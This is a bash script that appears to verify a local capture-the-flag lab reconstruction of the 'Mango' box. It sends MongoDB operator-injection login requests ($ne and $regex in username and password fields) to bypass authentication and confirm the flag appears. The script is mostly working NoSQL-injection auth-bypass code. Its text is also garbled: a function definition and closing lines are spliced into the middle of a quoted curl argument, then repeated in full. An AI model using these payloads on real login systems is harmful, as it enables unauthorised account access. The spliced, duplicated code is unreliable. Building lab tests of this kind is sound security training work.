#!/bin/bash
set -euo pipefail

target="${1:-http://127.0.0.1:18080}"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
web_flag="$(python3 -c 'import json; print(json.load(open("labs/htb-mango/flags/releases/1.0.0.json"))["flags"]["web"])')"

# The reconstruction iterates the MongoDB find() cursor. A broad $ne bypass
# may match multiple accounts, so assert only the redirect and never assume
# MongoDB natural cursor order or a particular selected session identity.
ne_jar="$tmp/ne-bypass.cookies"
ne_headers="$tmp/ne-bypass.headers"
ne_body="$tmp/ne-bypass.body"
ne_status="$(curl -sS -D "$ne_headers" -o "$ne_body" -w '%{http_code}' \
    -c "$ne_jar" -b "$ne_jar" \
    -H 'Host: staging-order.mango.ttp' \
    --data-urlencode 'username[$ne]=not-a-user' \
    --data-urlencode 'password[$ne]=not-a-password' \
    --data-urlencode 'login=login' \
    "$target/")"
test "$ne_status" = "302"
grep -qi '^Location: home.php' "$ne_headers"
curl -fsS -b "$ne_jar" -H 'Host: staging-order.mango.ttp' \
    "$target/home.php" > "$tmp/ne-bypass.home"
grep -q 'Under Plantation' "$tmp/ne-bypass.home"

# A username-scoped $regex plus password $ne bypass reaches the admin record
# deterministically, without depending on MongoDB's natural cursor order.
admin_jar="$tmp/admin-ne.cookies"
admin_headers="$tmp/admin-ne.headers"
admin_body="$tmp/admin-ne.body"
admin_status="$(curl -sS -D "$admin_headers" -o "$admin_body" -w '%{http_code}' \
    -c "$admin_jar" -b "$admin_jar" \
    -H 'Host: staging-order.mango.ttp' \
    --data-urlencode 'username[$regex]=^adminlogin_with_regex() {
    local label="$1"
    local pattern="$2"
    local expected="$3"
    local jar="$tmp/$label.cookies"
    local headers="$tmp/$label.headers"
    local body="$tmp/$label.body"

    local status
    status="$(curl -sS -D "$headers" -o "$body" -w '%{http_code}' \
        -c "$jar" -b "$jar" \
        -H 'Host: staging-order.mango.ttp' \
        --data-urlencode 'username=admin' \
        --data-urlencode "password[$regex]=$pattern" \
        --data-urlencode 'login=login' \
        "$target/")"

    if [[ "$expected" == "success" ]]; then
        test "$status" = "302"
        grep -qi '^Location: home.php' "$headers"
        curl -fsS -b "$jar" -H 'Host: staging-order.mango.ttp' \
            "$target/home.php" | grep -Fq "$web_flag"
    else
        test "$status" = "200"
        ! grep -qi '^Location: home.php' "$headers"
    fi
}

regex='$regex'
login_with_regex "regex-match" '^t9K' "success"
login_with_regex "regex-miss" '^not-a-prefix' "failure"

echo 'Mango MongoDB $ne cursor bypass and $regex behavior passed'
 \
    --data-urlencode 'password[$ne]=not-a-password' \
    --data-urlencode 'login=login' \
    "$target/")"
test "$admin_status" = "302"
grep -qi '^Location: home.php' "$admin_headers"
curl -fsS -b "$admin_jar" -H 'Host: staging-order.mango.ttp' \
    "$target/home.php" > "$tmp/admin-ne.home"
grep -q 'Under Plantation' "$tmp/admin-ne.home"
grep -Fq "$web_flag" "$tmp/admin-ne.home"

login_with_regex() {
    local label="$1"
    local pattern="$2"
    local expected="$3"
    local jar="$tmp/$label.cookies"
    local headers="$tmp/$label.headers"
    local body="$tmp/$label.body"

    local status
    status="$(curl -sS -D "$headers" -o "$body" -w '%{http_code}' \
        -c "$jar" -b "$jar" \
        -H 'Host: staging-order.mango.ttp' \
        --data-urlencode 'username=admin' \
        --data-urlencode "password[$regex]=$pattern" \
        --data-urlencode 'login=login' \
        "$target/")"

    if [[ "$expected" == "success" ]]; then
        test "$status" = "302"
        grep -qi '^Location: home.php' "$headers"
        curl -fsS -b "$jar" -H 'Host: staging-order.mango.ttp' \
            "$target/home.php" | grep -Fq "$web_flag"
    else
        test "$status" = "200"
        ! grep -qi '^Location: home.php' "$headers"
    fi
}

regex='$regex'
login_with_regex "regex-match" '^t9K' "success"
login_with_regex "regex-miss" '^not-a-prefix' "failure"

echo 'Mango MongoDB $ne cursor bypass and $regex behavior passed'
